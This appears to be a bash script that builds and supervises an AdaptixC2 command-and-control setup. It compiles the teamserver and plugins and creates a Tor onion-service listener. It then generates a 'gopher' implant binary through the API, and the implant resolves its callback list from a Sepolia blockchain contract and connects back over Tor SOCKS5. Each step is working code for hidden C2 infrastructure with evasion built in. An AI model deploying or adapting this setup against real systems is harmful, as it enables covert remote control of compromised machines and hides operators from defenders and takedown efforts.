#!/bin/bash
# Long-running AdaptixC2 test stack (run inside the adaptix-builder container with
# --network host so tor and the gopher can use the host's proxy):
#   teamserver (gopher extenders only, API on 127.0.0.1:4321)
#   GopherTCP listener "tor1" in tor_mode=managed (tor reaches the Tor network through TOR_PROXY)
#   client tor (SOCKS5 127.0.0.1:19050) for the gopher
#   gopher (linux/amd64) that resolves its callback list from the Sepolia registry and dials
#   through SOCKS5, so the teamserver only ever sees 127.0.0.1.
# Required env: TS_PASSWORD, TOR_PROXY (host:port), CHAIN_CONTRACT, CHAIN_RPC, CHAIN_ID
# Optional:   ONION_PORT=4444, GOPHER_SOCKS=19050, KHARON=0 (1 also builds/loads the Kharon plugins)
set -uo pipefail
export PATH=/usr/local/go/bin:$PATH GOEXPERIMENT=jsonv2,greenteagc GOPROXY=${GOPROXY:-https://goproxy.cn,direct}
S=/w/AdaptixC2/AdaptixServer
D=/data
TS=$D/ts
ONION_PORT=${ONION_PORT:-4444}
GOPHER_SOCKS=${GOPHER_SOCKS:-19050}
LOG=$TS/ts.log
API=https://127.0.0.1:4321/endpoint
mkdir -p "$D/bin" "$TS" "$D/gopher" "$D/torclient"

log() { echo "[$(date +%H:%M:%S)] $*"; }

build() {
  log "building plugins + teamserver (first run only)"
  cd "$S"
  make -C extenders/gopher_listener_tcp >/dev/null 2>&1 && cp extenders/gopher_listener_tcp/dist/*.so extenders/gopher_listener_tcp/
  (cd extenders/gopher_agent && go build -buildmode=plugin -ldflags="-s -w" -o agent_gopher.so pl_main.go pl_utils.go)
  [ "${KHARON:-0}" = "1" ] && { make -C extenders/listener_kharon_http >/dev/null 2>&1 && cp extenders/listener_kharon_http/dist/*.so extenders/listener_kharon_http/; make -C extenders/agent_kharon plugin >/dev/null 2>&1 && cp extenders/agent_kharon/dist/agent_kharon.so extenders/agent_kharon/; }
  go build -buildvcs=false -ldflags="-s -w" -o "$D/bin/adaptixserver" .
}

write_profile() {
  python3 - <<'PY'
import os, re
s = open('/w/AdaptixC2/AdaptixServer/profile.yaml').read()
s = re.sub(r'\n    - "extenders/[^"]+"', '', s)
ext = '    - "extenders/gopher_listener_tcp/config.yaml"\n    - "extenders/gopher_agent/config.yaml"\n'
if os.environ.get('KHARON', '0') == '1':
    ext += '    - "extenders/listener_kharon_http/config.yaml"\n    - "extenders/agent_kharon/config.yaml"\n'
s = s.replace('  extenders:\n', '  extenders:\n' + ext)
s = re.sub(r'  interface: "[^"]*"', '  interface: "127.0.0.1"', s)       # API only on loopback
s = re.sub(r'  password: "[^"]*"', '  password: "%s"' % os.environ['TS_PASSWORD'], s)
open('/data/ts/profile.yaml', 'w').write(s)
PY
  cp "$S/404page.html" "$TS/" 2>/dev/null || true
  ln -sfn "$S/extenders" "$TS/extenders"
  [ -f "$TS/server.rsa.crt" ] || openssl req -x509 -nodes -newkey rsa:2048 -subj "/CN=adaptix-sh" -keyout "$TS/server.rsa.key" -out "$TS/server.rsa.crt" -days 3650 >/dev/null 2>&1
}

start_ts() {
  cd "$TS" && (nohup "$D/bin/adaptixserver" -profile profile.yaml >> "$LOG" 2>&1 &)
  for i in $(seq 1 30); do sleep 1; curl -sk -o /dev/null "$API/../" 2>/dev/null && break; done
  log "teamserver pid $(pgrep -f "$D/bin/adaptixserver" | head -1); plugin errors: $(grep -ci 'failed to open plugin' "$LOG" 2>/dev/null || echo 0)"
}

api() { curl -sk -X "$1" "$API$2" -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' ${3:+--data "$3"}; }
login() { TOKEN=$(curl -sk -X POST "$API/login" -H 'Content-Type: application/json' -d "{\"password\":\"$TS_PASSWORD\"}" | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])' 2>/dev/null); [ -n "$TOKEN" ]; }

ensure_listener() {
  login || { log "login failed"; return 1; }
  if api GET /listener/list | python3 -c 'import sys,json;sys.exit(0 if any(l["l_name"]=="tor1" for l in json.load(sys.stdin)) else 1)'; then
    log "listener tor1 already exists"
  else
    CFG=$(ONION_PORT="$ONION_PORT" TOR_PROXY="$TOR_PROXY" python3 -c 'import json,os;print(json.dumps({"name":"tor1","type":"GopherTCP","config":json.dumps({"host_bind":"127.0.0.1","port_bind":int(os.environ["ONION_PORT"]),"callback_addresses":"placeholder:"+os.environ["ONION_PORT"],"encrypt_key":"00112233445566778899aabbccddeeff","tcp_banner":"","timeout":60,"tor_mode":"managed","tor_proxy":os.environ["TOR_PROXY"]})}))')
    log "creating listener tor1 (tor_mode=managed via $TOR_PROXY; waits for onion)"
    api POST /listener/create "$CFG" | tee /dev/stderr | head -c 300; echo
  fi
  for i in $(seq 1 40); do
    ONION=$(api GET /listener/list | python3 -c 'import sys,json;r=[l for l in json.load(sys.stdin) if l["l_name"]=="tor1"];a=r[0]["l_agent_addr"] if r else "";print(a.split(":")[0] if ".onion" in a else "")' 2>/dev/null)
    [ -n "$ONION" ] && break
    sleep 3
  done
  [ -n "$ONION" ] || { log "no onion yet; tor log:"; tail -5 "$TS"/data/listener/tor-tor1/tor.log "$TS"/data/listener/tor-tor1/tor.stderr 2>/dev/null; return 1; }
  echo "$ONION" > "$D/onion.txt"
  log "onion: $ONION:$ONION_PORT"
}

ensure_client_tor() {
  pgrep -f "DataDirectory $D/torclient" >/dev/null && return 0
  (nohup tor --SocksPort 127.0.0.1:$GOPHER_SOCKS --DataDirectory "$D/torclient" --HTTPSProxy "$TOR_PROXY" --Log "notice file $D/torclient/log" >/dev/null 2>&1 &)
  for i in $(seq 1 40); do sleep 3; grep -q "Bootstrapped 100%" "$D/torclient/log" 2>/dev/null && break; done
  grep -q "Bootstrapped 100%" "$D/torclient/log" 2>/dev/null && log "client tor bootstrapped (SOCKS5 127.0.0.1:$GOPHER_SOCKS)" || { log "client tor bootstrap timeout"; tail -3 "$D/torclient/log" 2>/dev/null; return 1; }
}

ensure_gopher() {
  pgrep -f "$D/gopher/agent.bin" >/dev/null && return 0
  login || return 1
  AGCFG=$(CHAIN_RPC="$CHAIN_RPC" CHAIN_ID="$CHAIN_ID" CHAIN_CONTRACT="$CHAIN_CONTRACT" GOPHER_SOCKS="$GOPHER_SOCKS" python3 -c 'import json,os;print(json.dumps({"agent":"gopher","listener_name":["tor1"],"config":json.dumps({"os":"linux","arch":"amd64","reconn_timeout":"10s","reconn_count":1000,"tor_socks_port":int(os.environ["GOPHER_SOCKS"]),"chain_enabled":True,"chain_rpc":os.environ["CHAIN_RPC"],"chain_id":int(os.environ["CHAIN_ID"]),"chain_contract":os.environ["CHAIN_CONTRACT"],"chain_poll_sec":30})}))')
  api POST /agent/generate "$AGCFG" | python3 -c 'import sys,json,base64;r=json.load(sys.stdin);assert r.get("ok"),r;f,c=r["message"].split(":",1);open("/data/gopher/agent.bin","wb").write(base64.b64decode(c));print("gopher payload",len(base64.b64decode(c)),"bytes")' || return 1
  chmod +x "$D/gopher/agent.bin"
  start_gopher
}

start_gopher() {
  # HTTPS_PROXY lets the gopher's registry (RPC) calls leave the host; the SOCKS5 dial is raw TCP.
  (cd "$D/gopher" && HTTP_PROXY="http://$TOR_PROXY" HTTPS_PROXY="http://$TOR_PROXY" NO_PROXY="127.0.0.1,localhost" nohup "$D/gopher/agent.bin" >> "$D/gopher/gopher.log" 2>&1 &)
  log "gopher started pid $(pgrep -f "$D/gopher/agent.bin" | head -1)"
}

checkin() {
  api GET /agent/list | python3 -c 'import sys,json;a=[x for x in (json.load(sys.stdin) or []) if x.get("a_name")=="gopher" and x.get("a_mark")==""];print("online gophers:",len(a),"external_ip:",a[0]["a_external_ip"] if a else "-")' 2>/dev/null
}

for v in TS_PASSWORD TOR_PROXY CHAIN_CONTRACT CHAIN_RPC CHAIN_ID; do [ -n "${!v:-}" ] || { echo "missing env $v"; exit 1; }; done
[ -x "$D/bin/adaptixserver" ] || build
write_profile
start_ts
ensure_listener || true
ensure_client_tor || true
ensure_gopher || true
log "stack up; supervisor loop (restarts crashed processes every 15s)"
while true; do
  pgrep -f "$D/bin/adaptixserver" >/dev/null || { log "teamserver died; restarting"; start_ts; }
  pgrep -f "DataDirectory $D/torclient" >/dev/null || { log "client tor died; restarting"; ensure_client_tor; }
  pgrep -f "$D/gopher/agent.bin" >/dev/null || { log "gopher died; restarting"; start_gopher; }
  checkin 2>/dev/null | sed "s/^/[$(date +%H:%M:%S)] /"
  sleep 15
done
